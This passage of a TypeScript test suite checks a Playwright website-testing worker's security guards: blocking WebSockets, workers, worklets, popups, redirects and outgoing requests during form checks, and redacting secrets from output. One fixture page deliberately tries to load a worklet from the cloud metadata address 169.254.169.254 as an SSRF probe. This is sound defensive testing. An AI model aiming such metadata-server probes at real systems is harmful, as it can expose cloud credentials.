                      await audioCtx2.audioWorklet.addModule('/audio-processor.js');
                      window.__audioWorkletGuardedLoaded = true;
                    } catch (e) {
                      window.__audioWorkletGuardedBlocked = e.name;
                    }
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 9. External AudioWorklet/PaintWorklet SSRF fixture
      if (pathname === '/external-worklet-ssrf') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>External Worklet SSRF</title></head>
            <body>
              <main>
                <h1>External Worklet SSRF</h1>
                <script>
                  // Attempt to load AudioWorklet from external origin
                  (async function() {
                    try {
                      const audioCtx = new AudioContext();
                      await audioCtx.audioWorklet.addModule('${externalOrigin}/audio-processor.js');
                      window.__externalAudioWorkletLoaded = true;
                    } catch (e) {
                      window.__externalAudioWorkletBlocked = e.name;
                    }
                  })();

                  // Attempt to load PaintWorklet from external origin
                  (async function() {
                    try {
                      await CSS.paintWorklet.addModule('${externalOrigin}/paint-processor.js');
                      window.__externalPaintWorkletLoaded = true;
                    } catch (e) {
                      window.__externalPaintWorkletBlocked = e.name;
                    }
                  })();

                  // Attempt to load from metadata server (SSRF)
                  (async function() {
                    try {
                      const audioCtx = new AudioContext();
                      await audioCtx.audioWorklet.addModule('http://169.254.169.254/latest/meta-data');
                      window.__ssrfAudioWorkletLoaded = true;
                    } catch (e) {
                      window.__ssrfAudioWorkletBlocked = e.name;
                    }
                  })();
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      res.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<html><head><title>404</title></head><body>404</body></html>');
    });

    fixtureServer.on('upgrade', (req, socket) => {
      const s = socket as Socket;
      openSockets.add(s);
      s.on('error', () => undefined);
      s.on('close', () => openSockets.delete(s));

      const reqUrl = new URL(req.url ?? '/', 'http://127.0.0.1');
      if (reqUrl.pathname === '/ws-open-ok') {
        wsOpenOkUpgrades += 1;
        writeWebSocketHandshake(req, s);
        let recvBuf = Buffer.alloc(0);
        s.on('data', (chunk: Buffer) => {
          recvBuf = Buffer.concat([recvBuf, chunk]);
          while (recvBuf.length >= 2) {
            const firstByte = recvBuf[0]!;
            const secondByte = recvBuf[1]!;
            const opcode = firstByte & 0x0f;
            const masked = (secondByte & 0x80) !== 0;
            let payloadLen = secondByte & 0x7f;
            let offset = 2;
            if (payloadLen === 126) {
              if (recvBuf.length < 4) {
                break;
              }
              payloadLen = recvBuf.readUInt16BE(2);
              offset = 4;
            } else if (payloadLen === 127) {
              if (recvBuf.length < 10) {
                break;
              }
              payloadLen = Number(recvBuf.readBigUInt64BE(2));
              offset = 10;
            }
            const maskLen = masked ? 4 : 0;
            if (recvBuf.length < offset + maskLen + payloadLen) {
              break;
            }
            // Count only WebSocket data frames (continuation/text/binary), ignoring close/ping/pong control frames.
            if (opcode === 0x0 || opcode === 0x1 || opcode === 0x2) {
              fixtureWsFrames += 1;
            }
            recvBuf = recvBuf.subarray(offset + maskLen + payloadLen);
          }
        });
        return;
      }

      fixtureWsUpgrades += 1;
      writeWebSocketHandshake(req, s);
    });

    await new Promise<void>((resolve) => {
      fixtureServer.listen(0, '127.0.0.1', () => resolve());
    });
    const port = (fixtureServer.address() as AddressInfo).port;
    fixtureOrigin = `http://127.0.0.1:${port}`;
  });

  beforeEach(() => {
    externalHttpHits = 0;
    externalWsUpgrades = 0;
    fixtureWsUpgrades = 0;
    wsOpenOkUpgrades = 0;
    fixtureWsFrames = 0;
    safePostHits = 0;
    getSubmitHits = 0;
    logoutHits = 0;
    deleteHits = 0;
    popupDestHits = 0;
    safeWorkerScriptHits = 0;
    workerSafeGetHits = 0;
    guardedWorkerScriptHits = 0;
    workerSideEffectHits = 0;
    sharedWorkerScriptHits = 0;
    sharedSideEffectHits = 0;
    dynamicWorkerScriptHits = 0;
    dynamicWorkerSideEffectHits = 0;
    tamperWorkerHits = 0;
    restorePostLeakHits = 0;
    delayedRestoreVisitCount = 0;
    cleanupAsyncLeakHits = 0;
    failRestoreEndpoint = false;
    audioWorkletModuleHits = 0;
    paintWorkletModuleHits = 0;
    audioWorkletSideEffectHits = 0;
    paintWorkletSideEffectHits = 0;
  });

  afterAll(async () => {
    for (const s of openSockets) {
      s.destroy();
    }
    fixtureServer.closeAllConnections?.();
    externalServer.closeAllConnections?.();
    await new Promise<void>((resolve, reject) => {
      fixtureServer.close((err) => (err ? reject(err) : resolve()));
    });
    await new Promise<void>((resolve, reject) => {
      externalServer.close((err) => (err ? reject(err) : resolve()));
    });
    await rm(tempArtifactsDir, { recursive: true, force: true });
  });

  async function createRunner(overrides: Record<string, string> = {}) {
    const config = parseWorkerConfig({
      NODE_ENV: 'test',
      WORKER_SHARED_SECRET: TEST_SECRET,
      WORKER_ARTIFACTS_DIR: tempArtifactsDir,
      LOCAL_TEST_FIXTURE_ORIGIN: fixtureOrigin,
      WORKER_EXECUTION_TIMEOUT_MS: '20000',
      WORKER_NAVIGATION_TIMEOUT_MS: '5000',
      WORKER_MAX_NAVIGATION_ACTIONS: '5',
      WORKER_MAX_FORMS_TO_TEST: '10',
      WORKER_ACTION_TIMEOUT_MS: '4000',
      ...overrides,
    });
    await ensureArtifactsDirectories(config.artifactsDir, config.screenshotsDir);
    const security = new WorkerUrlSecurityService(
      async (hostname: string) => {
        if (hostname === 'external-public.example.org') {
          return [{ address: '93.184.216.34', family: 4 }];
        }
        return defaultDnsResolver(hostname);
      },
      {
        localTestFixtureOrigin: config.localTestFixtureOrigin,
      },
    );
    return {
      config,
      security,
      runner: new PlaywrightJobRunner(config, security),
    };
  }

  function makeJob(testRunId: string, pathSuffix: string): ExecutionJobRequest {
    const targetUrl = `${fixtureOrigin}${pathSuffix}`;
    return {
      testRunId,
      websiteUrl: targetUrl,
      testGoal: 'Verify Milestone 5B security hardening controls',
      plan: {
        plan_id: 'plan-m5b-sec',
        target_url: targetUrl,
        goal: 'Verify Milestone 5B security hardening controls',
        strategy: 'deterministic-baseline',
        estimated_steps: 3,
        steps: [
          {
            step_number: 1,
            action: 'navigate',
            description: 'Navigate to fixture',
            target: targetUrl,
            expected_result: 'HTTP < 400',
          },
          {
            step_number: 2,
            action: 'assert_page_ready',
            description: 'Verify readiness',
            target: 'main',
            expected_result: 'Content visible',
          },
          {
            step_number: 3,
            action: 'check_runtime_errors',
            description: 'Check runtime errors',
            target: targetUrl,
            expected_result: 'Zero errors',
          },
        ],
        assertions: ['Entry URL returns HTTP < 400'],
      },
    };
  }

  it('Task 1: blocks WebSocket connections and outgoing WS messages during guarded form checks and enforces SSRF validation on WS', async () => {
    const { runner } = await createRunner();

    const newWsResult = await runner.executeJob(
      makeJob('m5b-sec-ws-1', '/ws-during-form'),
    );
    expect(newWsResult.status).toBe('passed');
    expect(fixtureWsUpgrades).toBe(0);
    expect(externalWsUpgrades).toBe(0);
    expect(safePostHits).toBe(0);
    expect(getSubmitHits).toBe(0);
    expect(
      newWsResult.blockedRequests.some((b) => b.resourceType === 'websocket'),
    ).toBe(true);

    const formActions = (newWsResult.interactiveTesting?.actions ?? []).filter(
      (a) => a.category === 'form' && a.actionType !== 'skip_form_interaction',
    );
    expect(formActions).toHaveLength(2);
    for (const action of formActions) {
      expect(action.status).toBe('failed');
      expect(action.evidence.ruleHint).toBe(
        'FORM_VALIDATION_MUTATION_ATTEMPTED',
      );
    }

    // Pre-existing WS opened on load reaches OPEN state, SSRF WS blocked,
    // and WS send() during guarded form test is blocked with zero frames delivered.
    const existingWsResult = await runner.executeJob(
      makeJob('m5b-sec-ws-2', '/ws-preexisting-send'),
    );
    expect(existingWsResult.pageErrors).toEqual([]);
    expect(existingWsResult.error).toBeNull();
    expect(existingWsResult.status).toBe('passed');
    expect(wsOpenOkUpgrades).toBe(1);
    expect(externalWsUpgrades).toBe(0);
    expect(fixtureWsUpgrades).toBe(0);
    expect(fixtureWsFrames).toBe(0);
    const sendFormAction = existingWsResult.interactiveTesting?.actions.find(
      (a) => a.target === '#wss-name' || a.target === '#ws-send-form',
    );
    expect(sendFormAction?.status).toBe('failed');
    expect(sendFormAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );
    expect(sendFormAction?.evidence.blockedMethod).toBe('WS_SEND');
    expect(
      existingWsResult.blockedRequests.some(
        (b) =>
          b.resourceType === 'websocket' &&
          /outgoing WebSocket message/i.test(b.reason),
      ),
    ).toBe(true);
    expect(
      existingWsResult.blockedRequests.filter(
        (b) => b.resourceType === 'websocket',
      ).length,
    ).toBeGreaterThanOrEqual(3);
  });

  it('Task 2: fails closed by blocking Dedicated Workers and SharedWorkers synchronously everywhere and reporting WEB_WORKER_UNSUPPORTED', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-worker-1', '/worker-and-sharedworker'),
    );

    expect(result.status).toBe('passed');
    // Unconditional fail-closed policy: neither load-time nor form-time Workers/SharedWorkers execute.
    expect(safeWorkerScriptHits).toBe(0);
    expect(workerSafeGetHits).toBe(0);
    expect(guardedWorkerScriptHits).toBe(0);
    expect(workerSideEffectHits).toBe(0);
    expect(sharedWorkerScriptHits).toBe(0);
    expect(sharedSideEffectHits).toBe(0);
    expect(fixtureWsUpgrades).toBe(0);
    expect(safePostHits).toBe(0);

    expect(
      result.blockedRequests.some((b) => b.resourceType === 'sharedworker'),
    ).toBe(true);
    expect(
      result.blockedRequests.some((b) => b.resourceType === 'worker'),
    ).toBe(true);
    expect(
      result.skippedChecks?.some(
        (s) => s.reasonCode === 'WEB_WORKER_UNSUPPORTED',
      ),
    ).toBe(true);

    const workerSpawnAction = result.interactiveTesting?.actions.find(
      (a) => a.target === '#worker-spawn-form',
    );
    expect(workerSpawnAction?.status).toBe('failed');
    expect(workerSpawnAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );
  });

  it('Task 3: skips static target=_blank/formtarget=_blank forms conservatively and accounts for runtime popup/unattached-frame attempts so guarded form tests fail safely', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-popup-1', '/popup-and-blank-forms'),
    );

    expect(result.status).toBe('passed');
    expect(popupDestHits).toBe(0);
    expect(safePostHits).toBe(0);

    const actions = result.interactiveTesting?.actions ?? [];
    expect(
      actions.find((a) => a.target === '#static-blank-form')?.skipReasonCode,
    ).toBe('POPUP_TARGET_SKIPPED');
    expect(
      actions.find((a) => a.target === '#static-formtarget-form')
        ?.skipReasonCode,
    ).toBe('POPUP_TARGET_SKIPPED');

    const runtimePopupAction = actions.find(
      (a) => a.target === '#runtime-popup-form',
    );
    expect(runtimePopupAction?.status).toBe('failed');
    expect(runtimePopupAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );

    const aboutBlankAction = actions.find(
      (a) => a.target === '#runtime-about-blank-form',
    );
    expect(aboutBlankAction?.status).toBe('failed');
    expect(aboutBlankAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );

    expect(
      result.blockedRequests.some(
        (b) =>
          b.resourceType === 'popup' &&
          b.reason.includes('PAGE_LIMIT_EXCEEDED'),
      ),
    ).toBe(true);
  });

  it('Task 4: blocks cross-origin redirects, destructive GET redirects, JS GET submissions, and passive destructive GET subresources before hitting destination servers', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-redir-1', '/redirect-security-forms'),
    );

    expect(result.status).toBe('passed');
    expect(externalHttpHits).toBe(0);
    expect(logoutHits).toBe(0);
    expect(deleteHits).toBe(0);
    expect(getSubmitHits).toBe(0);
    expect(safePostHits).toBe(0);

    const executedFormActions = (
      result.interactiveTesting?.actions ?? []
    ).filter((a) => a.category === 'form');
    expect(executedFormActions).toHaveLength(5);
    for (const action of executedFormActions) {
      expect(action.status).toBe('failed');
      expect(action.evidence.ruleHint).toBe(
        'FORM_VALIDATION_MUTATION_ATTEMPTED',
      );
    }
    expect(result.blockedRequests.length).toBeGreaterThanOrEqual(5);
  });

  it('Task 5 & Task 6: restores live values/checkbox/radio/select on submit-click timeout, blocks async cleanup requests, never leaks secrets, and always deactivates guard', async () => {
    const { security } = await createRunner();
    const browser = await chromium.launch({ headless: true });
    try {
      const context = await browser.newContext({
        acceptDownloads: false,
        serviceWorkers: 'block',
      });
      let mutatingGuard: MutatingRequestGuardState =
        createInactiveMutatingGuard(fixtureOrigin);
      let blockedWhileGuardActive = 0;

      await context.route('**/*', async (route, req) => {
        let isMainFrameNav = false;
        try {
          isMainFrameNav =
            req.isNavigationRequest() && req.frame() === page.mainFrame();
        } catch {
          isMainFrameNav = false;
        }
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl: req.url(),
          reqMethod: req.method(),
          resourceType: req.resourceType(),
          isNavigationRequest: req.isNavigationRequest(),
          isMainFrameNavigation: isMainFrameNav,
        });
        if (decision.blocked) {
          blockedWhileGuardActive += 1;
          if (decision.isMethodMutation) {
            mutatingGuard.blockedMethods.push(req.method().toUpperCase());
          }
          mutatingGuard.blockedRequests.push({
            method: req.method().toUpperCase(),
            resourceType: req.resourceType(),
            reason: decision.reason ?? 'Blocked by guard',
          });
          await route.abort(decision.abortCode ?? 'blockedbyclient');
          return;
        }
        if (decision.isAuthorizedRestore && mutatingGuard.restoreAuthorization) {
          mutatingGuard.restoreAuthorization.consumed = true;
        }
        await route.continue();
      });

      const page = await context.newPage();
      const targetUrl = `${fixtureOrigin}/exception-cleanup`;
      await page.goto(targetUrl, { waitUntil: 'load' });

      // Arm click blocker overlay so submit click times out while cleanup events trigger async leak attempt.
      await page.evaluate(() => {
        const blocker = document.getElementById('click-blocker');
        if (blocker) {
          blocker.style.display = 'block';
        }
        (
          window as unknown as { __enableAsyncCleanupLeak: boolean }
        ).__enableAsyncCleanupLeak = true;
      });

      const entry: FormActionPlanEntry = {
        action: {
          actionId: 'act-cleanup-timeout',
          actionType: 'test_form_required_fields',
          category: 'form',
          target: '#cleanup-form',
          selector: '#cleanup-form',
          targetDescription: '<form#cleanup-form>',
          riskLevel: 'REVERSIBLE',
          reason: 'Timeout cleanup test',
          expectedOutcome: 'Restores fields and blocks async cleanup leak',
          timeoutMs: 350,
        },
        effectiveMethod: 'post',
        submitSelector: '#cl-submit',
        form: {
          formIndex: 0,
          selector: '#cleanup-form',
          visible: true,
          actionRaw: '/api/safe-prefs',
          method: 'post',
          targetAttr: null,
          enctype: null,
          hasNovalidate: false,
          hasOnsubmitAttribute: false,
          idAttr: 'cleanup-form',
          nameAttr: null,
          classAttr: null,
          ariaLabel: null,
          dataTestId: null,
          headingContext: null,
          fields: [],
          submitControls: [],
        },
      };

      const guardTransitions: boolean[] = [];
      const result = await executeFormValidationAction({
        page,
        entry,
        initialRawPageUrl: targetUrl,
        sanitizedPageUrl: targetUrl,
        authorizedOrigin: fixtureOrigin,
        remainingBudgetMs: () => 5000,
        setMutatingGuard: (guard) => {
          mutatingGuard = guard;
          guardTransitions.push(guard.active);
        },
      });

      // Click timed out AND async cleanup leak triggered during restoreFormFields must be caught before deactivation!
      expect(result.status).toBe('failed');
      expect(cleanupAsyncLeakHits).toBe(0);
      expect(blockedWhileGuardActive).toBeGreaterThanOrEqual(1);
      expect(guardTransitions).toEqual([true, false]);
      expect(mutatingGuard.active).toBe(false);
      expect(result.evidence.stateRestored).toBe(true);
      expect(result.evidence.ruleHint).toBe('FORM_INTERACTION_TIMEOUT');

      // Verify all non-sensitive live values (text, textarea, checkbox, radio, select) restored & sensitive hidden/OTP untouched.
      const domAfter = await page.evaluate(() => ({
        nameValue: (document.getElementById('cl-name') as HTMLInputElement).value,
        bioValue: (document.getElementById('cl-bio') as HTMLTextAreaElement).value,
        hiddenValue: (document.getElementById('cl-hidden') as HTMLInputElement).value,
        otpValue: (document.getElementById('cl-otp') as HTMLInputElement).value,
        termsChecked: (document.getElementById('cl-terms') as HTMLInputElement).checked,
        r1Checked: (document.getElementById('cl-r1') as HTMLInputElement).checked,
        r2Checked: (document.getElementById('cl-r2') as HTMLInputElement).checked,
        planIndex: (document.getElementById('cl-plan') as HTMLSelectElement).selectedIndex,
      }));
      expect(domAfter).toEqual({
        nameValue: 'LiveCustomName',
        bioValue: 'LiveCustomBio',
        hiddenValue: 'UltraSecretHidden!42',
        otpValue: 'UltraSecretOtp!42',
        termsChecked: true,
        r1Checked: false,
        r2Checked: true,
        planIndex: 2,
      });

      // Sensitive values must never leak into result output.
      expect(JSON.stringify(result)).not.toContain('UltraSecretHidden!42');
      expect(JSON.stringify(result)).not.toContain('UltraSecretOtp!42');
      expect(JSON.stringify(result)).not.toContain('LiveCustomName');
      expect(JSON.stringify(result)).not.toContain('LiveCustomBio');

      // Guard must be deactivated after cleanup: subsequent normal fetch succeeds.
      const postCleanupStatus = await page.evaluate(async () => {
        const res = await fetch('/api/after-cleanup');
        return res.status;
      });
      expect(postCleanupStatus).toBe(200);

      // Also verify that when validation itself passes, an async request triggered ONLY during cleanup
      // restoration still fails the form check safely and never reaches the server.
      await page.evaluate(() => {
        const blocker = document.getElementById('click-blocker');
        if (blocker) blocker.style.display = 'none';
      });
      blockedWhileGuardActive = 0;
      const cleanupDowngradeResult = await executeFormValidationAction({
        page,
        entry: {
          ...entry,
          action: {
            ...entry.action,
            actionId: 'act-cleanup-downgrade',
            timeoutMs: 3000,
          },
        },
        initialRawPageUrl: targetUrl,
        sanitizedPageUrl: targetUrl,
        authorizedOrigin: fixtureOrigin,
        remainingBudgetMs: () => 5000,
        setMutatingGuard: (guard) => {
          mutatingGuard = guard;
        },
      });
      expect(cleanupAsyncLeakHits).toBe(0);
      expect(blockedWhileGuardActive).toBeGreaterThanOrEqual(1);
      expect(cleanupDowngradeResult.status).toBe('failed');
      expect(cleanupDowngradeResult.evidence.ruleHint).toBe(
        'FORM_VALIDATION_MUTATION_ATTEMPTED',
      );
      expect(cleanupDowngradeResult.evidence.stateRestored).toBe(true);
      expect(mutatingGuard.active).toBe(false);
      expect(security).toBeDefined();
    } finally {
      await browser.close();
    }
  });

  it('Task 5: restores entry URL after exception when reachable, and reports stateRestored=false honestly when form detaches or entry URL restore fails', async () => {
    const browser = await chromium.launch({ headless: true });
    try {
      const context = await browser.newContext({
        acceptDownloads: false,
        serviceWorkers: 'block',
      });
      let mutatingGuard: MutatingRequestGuardState =
        createInactiveMutatingGuard(fixtureOrigin);

      await context.route('**/*', async (route, req) => {
        let isMainFrameNav = false;
        try {
          isMainFrameNav =
            req.isNavigationRequest() && req.frame() === page.mainFrame();
        } catch {
          isMainFrameNav = false;
        }
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl: req.url(),
          reqMethod: req.method(),
          resourceType: req.resourceType(),
          isNavigationRequest: req.isNavigationRequest(),
          isMainFrameNavigation: isMainFrameNav,
        });
        if (decision.blocked) {
          mutatingGuard.blockedRequests.push({
            method: req.method().toUpperCase(),
            resourceType: req.resourceType(),
            reason: decision.reason ?? 'Blocked by guard',
          });
          await route.abort(decision.abortCode ?? 'blockedbyclient');
          return;
        }
        if (decision.isAuthorizedRestore && mutatingGuard.restoreAuthorization) {
          mutatingGuard.restoreAuthorization.consumed = true;
        }
        await route.continue();
      });

      const page = await context.newPage();
      const targetUrl = `${fixtureOrigin}/exception-cleanup`;
      await page.goto(targetUrl, { waitUntil: 'load' });

      const entry: FormActionPlanEntry = {
        action: {
          actionId: 'act-cleanup-dom-err',
          actionType: 'test_form_required_fields',
          category: 'form',
          target: '#cleanup-form',
          selector: '#cleanup-form',
          targetDescription: '<form#cleanup-form>',
          riskLevel: 'REVERSIBLE',
          reason: 'Exception cleanup honesty test',
          expectedOutcome: 'Restores URL or reports failure honestly',
          timeoutMs: 300,
        },
        effectiveMethod: 'post',
        submitSelector: '#cl-submit',
        form: {
          formIndex: 0,
          selector: '#cleanup-form',
          visible: true,
          actionRaw: '/api/safe-prefs',
          method: 'post',
          targetAttr: null,
          enctype: null,
          hasNovalidate: false,
          hasOnsubmitAttribute: false,
          idAttr: 'cleanup-form',
          nameAttr: null,
          classAttr: null,
          ariaLabel: null,
          dataTestId: null,
          headingContext: null,
          fields: [],
          submitControls: [],
        },
      };

      // Case 1: pushState + occluded click throws timeout -> entry URL is restored, guard deactivated.
      await page.evaluate(() => {
        const blocker = document.getElementById('click-blocker');
        if (blocker) blocker.style.display = 'block';
        document.getElementById('cl-name')?.addEventListener('change', () => {
          history.pushState({}, '', '/mutated-before-exception');
        });
      });

      const urlRestoreResult = await executeFormValidationAction({
        page,
        entry,
        initialRawPageUrl: targetUrl,
        sanitizedPageUrl: targetUrl,
        authorizedOrigin: fixtureOrigin,
        remainingBudgetMs: () => 5000,
        setMutatingGuard: (guard) => {
          mutatingGuard = guard;
        },
      });
      expect(urlRestoreResult.status).toBe('failed');
      expect(page.url()).toBe(targetUrl);
      expect(urlRestoreResult.evidence.stateRestored).toBe(true);
      expect(mutatingGuard.active).toBe(false);

      // Case 2: Form detaches itself on change AND click fails -> stateRestored MUST be false!
      await page.evaluate(() => {
        const blocker = document.getElementById('click-blocker');
        if (blocker) blocker.style.display = 'block';
        document.getElementById('cl-name')?.addEventListener('change', () => {
          document.getElementById('cleanup-form')?.remove();
        });
      });
      // Because form is removed during preparation, prepared.found === false -> skipped,
      // AND cleanup attempted because mutatedFields=true; stateRestored must be FALSE!
      const detachedDuringPrep = await executeFormValidationAction({
        page,
        entry,
        initialRawPageUrl: targetUrl,
        sanitizedPageUrl: targetUrl,
        authorizedOrigin: fixtureOrigin,
        remainingBudgetMs: () => 5000,
        setMutatingGuard: (guard) => {
          mutatingGuard = guard;
        },
      });
      expect(detachedDuringPrep.evidence.stateRestored).toBe(false);
      expect(String(detachedDuringPrep.evidence.restorationError)).toMatch(
        /detached/i,
      );
      expect(mutatingGuard.active).toBe(false);

      // Case 3: Restore URL fails with HTTP 500 -> stateRestored MUST be false!
      await page.goto(targetUrl, { waitUntil: 'load' });
      await page.evaluate(() => {
        const blocker = document.getElementById('click-blocker');
        if (blocker) blocker.style.display = 'block';
        document.getElementById('cl-name')?.addEventListener('change', () => {
          history.pushState({}, '', '/mutated-url-500');
        });
      });
      failRestoreEndpoint = true;
      const failedUrlRestore = await executeFormValidationAction({
        page,
        entry,
        initialRawPageUrl: targetUrl,
        sanitizedPageUrl: targetUrl,
        authorizedOrigin: fixtureOrigin,
        remainingBudgetMs: () => 5000,
        setMutatingGuard: (guard) => {
          mutatingGuard = guard;
        },
      });
      expect(failedUrlRestore.status).toBe('failed');
      expect(failedUrlRestore.evidence.stateRestored).toBe(false);
      expect(String(failedUrlRestore.evidence.restorationError)).toMatch(/500/);
      expect(mutatingGuard.active).toBe(false);
    } finally {
      await browser.close();
    }
  });

  it('Task 7: revalidates runtime formaction, formmethod, and formtarget mutations immediately before click and restores mutated fields', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-runtime-mut-1', '/runtime-mutation-forms'),
    );

    expect(result.status).toBe('passed');
    expect(externalHttpHits).toBe(0);
    expect(deleteHits).toBe(0);
    expect(getSubmitHits).toBe(0);
    expect(popupDestHits).toBe(0);
    expect(safePostHits).toBe(0);

    const actions = result.interactiveTesting?.actions ?? [];
    const byTarget = new Map(actions.map((a) => [a.target, a]));

    expect(byTarget.get('#mut-action-ext')).toMatchObject({
      status: 'skipped',
      skipReasonCode: 'EXTERNAL_FORM_ACTION',
    });
    expect(byTarget.get('#mut-action-destructive')).toMatchObject({
      status: 'skipped',
      skipReasonCode: 'IRREVERSIBLE_OR_ACCOUNT_FORM_SKIPPED',
    });
    expect(byTarget.get('#mut-method-get')).toMatchObject({
      status: 'skipped',
      skipReasonCode: 'GET_FORM_SUBMISSION_SKIPPED',
    });
    expect(byTarget.get('#mut-target-blank')).toMatchObject({
      status: 'skipped',
      skipReasonCode: 'POPUP_TARGET_SKIPPED',
    });
  });

  it('Priority 5: redacts WebSocket credentials, sensitive query parameters, and consoleErrors in PlaywrightJobRunner output', async () => {
    const { runner } = await createRunner();
    const wsRedactResult = await runner.executeJob(
      makeJob('m5b-sec-redact-ws', '/ws-secret-redaction'),
    );

    expect(wsRedactResult.status).toBe('passed');
    expect(externalWsUpgrades).toBe(0);
    expect(
      wsRedactResult.blockedRequests.some(
        (b) => b.resourceType === 'websocket',
      ),
    ).toBe(true);

    const wsSerialized = JSON.stringify(wsRedactResult);
    for (const secret of [
      'alice',
      'TopSecretPass99',
      'TokSecret11',
      'SessSecret22',
      'AuthKey33',
      'AccKey44',
      'PrivKey55',
      'BearerSecret66',
    ]) {
      expect(wsSerialized).not.toContain(secret);
    }
    expect(wsSerialized).toContain('room=qa');

    const consoleRedactResult = await runner.executeJob(
      makeJob('m5b-sec-redact-console', '/ws-secret-redaction?emitConsole=1'),
    );
    expect(externalWsUpgrades).toBe(0);
    expect(consoleRedactResult.consoleErrors.length).toBeGreaterThanOrEqual(1);
    const consoleSerialized = JSON.stringify(consoleRedactResult);
    for (const secret of [
      'alice',
      'TopSecretPass99',
      'TokSecret11',
      'SessSecret22',
      'AuthKey33',
      'AccKey44',
      'PrivKey55',
      'BearerSecret66',
      'bob',
      'ConsolePass88',
      'ConsoleBearer99',
      'ConsolePriv00',
    ]) {
      expect(consoleSerialized).not.toContain(secret);
    }
    expect(
      consoleRedactResult.consoleErrors.some(
        (e) =>
          e.text.includes('bearer=REDACTED') &&
          e.text.includes('private_key=REDACTED'),
      ),
    ).toBe(true);
  });

  it('Priority 1 & 2: synchronously blocks Worker variants, dynamic iframes, srcdoc, and nested frames during active form guard with zero script or side-effect hits', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-dyn-iframe-1', '/dynamic-iframe-and-variants'),
    );

    expect(result.status).toBe('passed');
    expect(dynamicWorkerScriptHits).toBe(0);
    expect(dynamicWorkerSideEffectHits).toBe(0);
    expect(safePostHits).toBe(0);
    expect(
      result.skippedChecks?.some(
        (s) => s.reasonCode === 'WEB_WORKER_UNSUPPORTED',
      ),
    ).toBe(true);

    const workerBlocks = result.blockedRequests.filter(
      (b) => b.resourceType === 'worker',
    );
    expect(workerBlocks.length).toBeGreaterThanOrEqual(7);

    const formAction = result.interactiveTesting?.actions.find(
      (a) => a.target === '#dyn-worker-form',
    );
    expect(formAction?.status).toBe('failed');
    expect(formAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );
  });

  it('Priority 3: prevents website scripts from forging trusted bindings, tampering with globals/Worker, or suppressing blocked Worker detection', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-tamper-1', '/tamper-and-forge'),
    );

    expect(result.status).toBe('passed');
    expect(tamperWorkerHits).toBe(0);
    expect(safePostHits).toBe(0);

    const actions = result.interactiveTesting?.actions ?? [];
    const safeAction = actions.find((a) => a.target === '#safe-tamper-form');
    expect(safeAction?.status).toBe('passed');

    const bypassAction = actions.find(
      (a) => a.target === '#tamper-bypass-form',
    );
    expect(bypassAction?.status).toBe('failed');
    expect(bypassAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );
    expect(
      result.blockedRequests.some((b) => b.resourceType === 'worker'),
    ).toBe(true);
  });

  it('Priority 4 & 6: PlaywrightJobRunner keeps guard active through delayed restoration load, blocks page-initiated same-URL impersonation, and deactivates cleanly afterward', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-delayed-restore-1', '/delayed-restore-entry'),
    );

    expect(result.status).toBe('passed');
    expect(delayedRestoreVisitCount).toBeGreaterThanOrEqual(2);
    expect(restorePostLeakHits).toBe(0);
    expect(safePostHits).toBe(0);

    const formAction = result.interactiveTesting?.actions.find(
      (a) => a.target === '#delayed-restore-form',
    );
    expect(formAction?.status).toBe('failed');
    expect(formAction?.evidence.ruleHint).toBe(
      'FORM_VALIDATION_MUTATION_ATTEMPTED',
    );
    expect(formAction?.evidence.stateRestored).toBe(true);

    // Guard must deactivate cleanly after the run completes.
    const followUp = await runner.executeJob(
      makeJob('m5b-sec-delayed-restore-2', '/ws-secret-redaction'),
    );
    expect(followUp.status).toBe('passed');
  });

  it('Priority 4 & 6: PlaywrightJobRunner restores entry URLs containing fragments on exception and reports honest restoration', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-frag-restore-1', '/fragment-entry#step-2'),
    );

    expect(result.status).toBe('passed');
    expect(safePostHits).toBe(0);

    const formAction = result.interactiveTesting?.actions.find(
      (a) => a.target === '#frag-form',
    );
    expect(formAction?.status).toBe('failed');
    expect(formAction?.evidence.stateRestored).toBe(true);
  });

  it('Task 8: blocks AudioWorklet.addModule and CSS.paintWorklet.addModule synchronously on page load and during form interaction, with zero module or side-effect requests reaching the server', async () => {
    const { runner } = await createRunner();
    const result = await runner.executeJob(
      makeJob('m5b-sec-audioworklet-paintworklet-1', '/audioworklet-and-paintworklet'),
    );
    
    expect(result.status).toBe('passed');
    
    // Verify no AudioWorklet or PaintWorklet modules were loaded
    expect(audioWorkletModuleHits).toBe(0);
    expect(paintWorkletModuleHits).toBe(0);
    
    // Verify no side-effect requests reached the server
    expect(audioWorkletSideEffectHits).toBe(0);
    expect(paintWorkletSideEffectHits).toBe(0);
    
    // Verify that attempts were blocked and recorded
    expect(
      result.blockedRequests.some((b) => b.resourceType === 'audioworklet'),
    ).toBe(true);
    expect(
      result.blockedRequests.some((b) => b.resourceType === 'paintworklet'),
    ).toBe(true);
    
    // Verify blocking happened before website scripts executed (page load attempts)
    const audioWorkletBlock = result.blockedRequests.find(
      (b) => b.resourceType === 'audioworklet',
    );
